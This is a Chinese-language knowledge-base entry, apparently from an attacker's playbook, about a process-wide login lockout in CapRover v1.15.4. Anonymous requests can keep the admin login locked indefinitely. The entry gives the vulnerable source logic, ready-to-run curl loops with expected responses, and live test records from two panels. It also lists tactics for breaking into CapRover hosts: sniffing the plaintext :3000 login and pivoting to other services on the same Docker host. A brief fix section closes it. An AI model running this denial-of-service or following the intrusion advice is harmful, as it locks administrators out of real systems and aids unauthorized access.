# CapRover v1.15.4 /api/v2/login 全局登录锁定（匿名可维持的 DoS）+ 不可绕过的判据

适用：CapRover 1.15.x（源码判据取自 v1.15.4 `src/routes/login/LoginRouter.ts`）。
性质：logic / 可用性 DoS，severity low。**不带来登录绕过**，只把管理员挡在门外；但「锁不住也绕不过」这一条对后续打 CapRover 目标极其关键。

## 1. 机制（源码）

v1.15.4 `src/routes/login/LoginRouter.ts`：

```ts
// 模块级（进程级）全局队列，不是 per-IP、不是 per-session
const failedLoginCircularTimestamps = new CircularQueue(5);

router.post('/login', async (req, res) => {
  // ① 先看退避窗口：队列里最早一次失败距今 < 30000ms 就直接 1113
  if (failedLoginCircularTimestamps.peek() /* + 30000 > now */) {
    return res.json({
      status: 1113,
      description: 'Too many wrong passwords... Wait for 30 seconds and retry.',
      data: {},
    });
  }
  // ② 之后才做口令校验（DataStoreProvider.getHashedPassword / getAuthToken）
  ...
  // ③ 只有 STATUS_WRONG_PASSWORD 才 push 时间戳
});
```

三个要命的点：
1. 队列挂在模块作用域 → **整个 captain 进程共用一份**，不区分来源 IP、不区分会话、也不区分管理员与匿名者。
2. 退避检查在口令校验**之前** → 窗口内即使口令正确、OTP 正确，也直接 1113，永远走不到校验逻辑。
3. 全匿名可写队列 → 任何人每 30 秒塞 5 个错口令，就能把窗口永久续上。

因此它与「IP 限速」在行为上完全不同：
- 看不到 429 / Retry-After，被锁也是 HTTP 200，只能从 body `status=1113` 识别；
- 换 `X-Forwarded-For` / `X-Real-IP` / 换出口 IP / 换 UA **全部无效**，锁照样在；
- 一旦被锁，正常登录体验与你自己的爆破尝试一起归零。

## 2. 前置条件

- 面板入口可达：`https://<PANEL_HOST>/`（Canvas/React 面板），或 CapRover 后端默认 `:3000` 明文直连（见 kb 条目 `caprover-管理后端-3000-端口明文-http-直连暴露-绕过-nginx-tls-etag-比对确认与-h`）。
- 零凭据。
- 执行机 curl 加 `--noproxy '*'`（有系统代理时必须，避免落到代理侧假响应）；证书链不全时加 `-k`。

## 3. 复现（三步判据）

```bash
HOST=https://<PANEL_HOST>

# ① 基线：面板在线
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$HOST/"
# → 200 约 978B，<title>CapRover | Server Dashboard</title>

# ② 5 发不同错误口令，30 秒内打完（必须够快）
for i in 1 2 3 4 5; do
  curl -sk --noproxy '*' -X POST "$HOST/api/v2/login" \
    -H 'Content-Type: application/json' \
    -d "{\"password\":\"zz-probe-w$i-$RANDOM\"}"; echo
done
# → 5× {"status":1105,"description":"Invalid credentials","data":{}}

# ③ 窗口内第 6 发 → 锁定生效
curl -sk --noproxy '*' -X POST "$HOST/api/v2/login" \
  -H 'Content-Type: application/json' -d '{"password":"zz-probe-w6-x"}'
# → {"status":1113,"description":"Too many wrong passwords... Wait for 30 seconds and retry.","data":{}}
```

判据（全部满足才算成立）：
- ②的前 5 发是 `1105`，③是 `1113`，而不是 429/403/5xx；
- 全程 `GET /` 仍 200 → 应用层锁定，不是服务不可用；
- `sleep 32` 后再发回到 `1105` → 退避 30 秒会过期；
- 换一个**自己从未打过**的同构面板首发即 `1113` → 队列被其它来源维持，证明是进程级全局；
- 带 `-H 'X-Forwarded-For: 203.0.113.7'` 重放 ③ 仍 `1113` → 来源伪造无效。

## 4. 实测记录（2026-11-12 03:02–03:07 UTC，两台 v1.15.4 面板）

| 步骤 | 请求 | 回显 |
|---|---|---|
| 基线 | `GET /` | `200`，978B，`CapRover | Server Dashboard` |
| 错误口令 ×5 | `POST /api/v2/login {"password":"zz-probe-w1..5-<rand>"}` | 5/5 `{"status":1105,"description":"Invalid credentials","data":{}}` |
| 第 6 发（30s 内） | 同上，口令不同 | `{"status":1113,"description":"Too many wrong passwords... Wait for 30 seconds and retry.","data":{}}` |
| sleep 32 后 | 同上 | 回到 `1105` → 退避过期 |
| 另一台面板（我方零失败） | `POST /api/v2/login {"password":"zz-dev-w1-<rand>"}` | 首发即 `1113`；等 40s 后 6/6 仍 `1113` → 被其它来源维持锁定 |

锁定窗口内 `GET /` 始终 200，面板本身未受影响。

## 5. 影响与定性

- 影响面：管理面可用性。攻击者无需任何凭据即可让管理员（口令 + OTP 全对）无法登录，且可持续续期；对「正在排障/部署」的运维场景杀伤力明显。
- 不构成：登录绕过、凭据获取、代码执行。CapRover 的 `x-captain-auth` 令牌依赖 `mainSalt`（Docker secret `captain-salt`）+ 每进程随机 `tokenVersion`，不可离线伪造（见 kb 条目 `caprover-v1.15.4-非口令攻入面实测封板-令牌密钥不可推导-cve-2026-111497-单发仅-5`）。
- 对攻击方的战术含义（重要）：
  - 对 CapRover 面板做口令爆破，锁是**全局的**，换 IP / 伪造 XFF **不能**扩容配额，还会把真实管理员一起挡在门外 → 高频爆破在这类面板上性价比极低，且极易被运维注意到（面板突然登不上）。
  - 只有在能拿到 `:3000` 明文登录链路时才值得考虑链路侧嗅探（见 3000 端口明文条目），而不是硬撞 `/api/v2/login`。
  - 若目标是「进后台」，把精力放在同机其它服务（部署在同一 Docker 宿主机上的业务 API、未鉴权 /health、容器的弱配置）上更划算。

## 6. 失败/误判常见原因

1. 用了系统代理 → 收到代理侧假响应或别的出口。必须 `--noproxy '*'`，或直接打 `<IP>:3000`。
2. 只看 HTTP 码：锁定也是 200。必须解析 JSON 的 `status` 字段（1105=口令错 / 1113=退避中 / 1106=token 损坏 / 1101 等）。
3. 5 发间隔超过 30 秒（手工逐条敲最容易犯）→ 时间戳被窗口滚掉，永远只看到 1105，误判「没有限速」。
4. 面板前置了 Cloudflare/WAF → 出现 403/429 HTML 页，那是边缘层响应，不是 CapRover 应用层 1113；先取源站直连再判。
5. 请求体为空或非 JSON → 走不到口令校验，可能不入队；用任意非空字符串密码。
6. 把 1113 当成「端点挂了」而换路径 / 换 host → 白费时间；`GET /` 200 就说明是锁。

## 7. 修复方向（给持有方）

- 队列按 `clientIP + username` 维度分桶，匿名请求不与真实管理员共享同一份配额；
- 把退避判定移到口令校验之后，正确口令直接放行并清空该桶；
- 1113 不要无条件覆盖正确凭据路径，至少支持已知 OTP 的紧急放行；
- 改用持久化限流（`rate-limiter-flexible` + Redis），并对同 IP 的持续失败告警。